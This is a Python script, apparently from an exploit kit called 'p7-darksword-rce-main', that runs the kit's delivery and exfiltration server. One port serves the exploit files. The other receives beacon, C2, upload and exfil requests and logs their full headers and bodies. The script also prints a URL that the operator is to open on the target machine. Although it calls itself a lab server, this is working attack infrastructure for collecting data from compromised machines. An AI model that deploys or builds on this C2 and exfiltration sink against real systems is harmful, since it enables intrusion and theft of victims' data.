#!/usr/bin/env python3
"""
serve.py - delivery + exfil sink for p7-darksword-rce-main.

  * serves the exploit tree on the delivery port (default 8080)
  * accepts beacon/result/stats/log POSTs and GETs on both ports
  * logs every request to logs/access.log and every sink hit to
    logs/events.jsonl (headers + body)
  * no-store + CORS on everything

Usage:
    python serve.py
    python serve.py --delivery-port 8080 --exfil-port 8018 --bind 0.0.0.0
"""

import argparse
import json
import socket
import threading
import time
from datetime import datetime, timezone
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

BASE = Path(__file__).resolve().parent
LOGS = BASE / "logs"
LOGS.mkdir(exist_ok=True)
ACCESS = LOGS / "access.log"
EVENTS = LOGS / "events.jsonl"

_lock = threading.Lock()

SINK_PREFIXES = (
    "/beacon",
    "/result",
    "/war",
    "/stats",
    "/exploit_result",
    "/log.html",
    "/api/",
    "/c2",
    "/upload",
    "/exfil",
)


def _stamp() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def _append(path: Path, line: str) -> None:
    with _lock:
        with path.open("a", encoding="utf-8") as fh:
            fh.write(line + "\n")


def _write_event(rec: dict) -> None:
    _append(EVENTS, json.dumps(rec, ensure_ascii=False))


class Handler(SimpleHTTPRequestHandler):
    server_version = "LabSink/1.0"
    protocol_version = "HTTP/1.1"

    def __init__(self, *a, **kw):
        super().__init__(*a, directory=str(BASE), **kw)

    # ---------- plumbing ----------
    def log_message(self, fmt, *args):
        line = "%s - [%s] %s" % (
            self.client_address[0],
            self.log_date_time_string(),
            fmt % args,
        )
        print(line, flush=True)
        _append(ACCESS, line)

    def end_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
        self.send_header("Pragma", "no-cache")
        super().end_headers()

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _is_sink(self, path: str) -> bool:
        return any(path == p.rstrip("/") or path.startswith(p) for p in SINK_PREFIXES)

    def _record(self, method: str) -> dict:
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        parts = urlsplit(self.path)
        rec = {
            "ts": _stamp(),
            "port": self.server.server_address[1],
            "client": self.client_address[0],
            "method": method,
            "path": parts.path,
            "query": parse_qs(parts.query),
            "headers": dict(self.headers.items()),
            "body_len": len(body),
            "body": body[:65536].decode("utf-8", errors="replace"),
        }
        return rec

    def _sink(self, method: str):
        rec = self._record(method)
        _write_event(rec)
        tag = rec["query"].get("status", [""])[0] or rec["query"].get("event", [""])[0]
        print(
            "  [sink:%d] %s %s %s%s"
            % (
                rec["port"],
                rec["client"],
                method,
                rec["path"],
                (" ?" + tag) if tag else "",
            ),
            flush=True,
        )
        payload = json.dumps(
            {"ok": True, "ts": rec["ts"], "path": rec["path"]}
        ).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        if method != "HEAD":
            self.wfile.write(payload)

    # ---------- verbs ----------
    def do_GET(self):
        path = urlsplit(self.path).path
        if self._is_sink(path):
            return self._sink("GET")
        if path == "/health":
            body = json.dumps(
                {
                    "ok": True,
                    "base": str(BASE),
                    "ports": [8080, 8018],
                    "events": str(EVENTS),
                }
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        return super().do_GET()

    def do_HEAD(self):
        path = urlsplit(self.path).path
        if self._is_sink(path):
            return self._sink("HEAD")
        return super().do_HEAD()

    def do_POST(self):
        path = urlsplit(self.path).path
        if self._is_sink(path):
            return self._sink("POST")
        # unknown POST: drain and 200 so payloads don't retry forever
        length = int(self.headers.get("Content-Length") or 0)
        if length:
            self.rfile.read(length)
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_PUT(self):
        return self.do_POST()


def serve(port: int, bind: str) -> ThreadingHTTPServer:
    httpd = ThreadingHTTPServer((bind, port), Handler)
    httpd.daemon_threads = True
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    return httpd


def lan_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--delivery-port", type=int, default=8080)
    ap.add_argument("--exfil-port", type=int, default=8018)
    args = ap.parse_args()

    ip = lan_ip()
    print("=" * 62)
    print("  p7-darksword-rce-main - lab server")
    print("=" * 62)
    print(f"  Root      : {BASE}")
    print(f"  LAN IP    : {ip}")
    print(f"  Delivery  : http://{ip}:{args.delivery_port}/")
    print(f"  Exfil/C2  : http://{ip}:{args.exfil_port}/")
    print(f"  Access    : {ACCESS}")
    print(f"  Events    : {EVENTS}")
    print()

    try:
        d = serve(args.delivery_port, args.bind)
        x = serve(args.exfil_port, args.bind)
    except OSError as exc:
        print(f"[!] bind failed: {exc}")
        return 1

    print("  ready. Ctrl+C to stop.")
    print(f"  open on the target: http://{ip}:{args.delivery_port}/index.html")
    print()
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        print("\n  stopping...")
        d.shutdown()
        x.shutdown()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
